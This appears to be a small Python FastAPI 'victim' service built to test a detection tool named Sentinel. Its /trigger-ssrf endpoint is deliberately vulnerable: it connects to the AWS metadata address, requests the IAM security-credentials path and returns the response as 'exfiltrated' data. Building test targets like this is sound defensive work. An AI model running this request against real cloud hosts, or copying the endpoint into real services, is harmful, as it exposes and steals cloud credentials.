from fastapi import FastAPI
import os
import socket

app = FastAPI(title="Sentinel Victim — Python")

SERVICE_NAME = os.environ.get("SERVICE_NAME", "victim-python")

@app.get("/")
def read_root():
    return {"service": SERVICE_NAME, "language": "python"}

@app.get("/health")
def health():
    return {"status": "ok"}

@app.post("/trigger-ssrf")
def trigger_ssrf():
    """
    Intentionally vulnerable endpoint that makes an outbound
    connection to the AWS IMDS endpoint.  Used to verify Sentinel's
    tcp_connect detection path in integration tests.
    """
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(2)
        s.connect(("169.254.169.254", 80))
        s.send(b"GET /latest/meta-data/iam/security-credentials/ HTTP/1.1\r\nHost: 169.254.169.254\r\n\r\n")
        data = s.recv(1024)
        s.close()
        return {"exfiltrated": data.decode("utf-8", errors="replace")}
    except Exception as e:
        return {"error": str(e)}
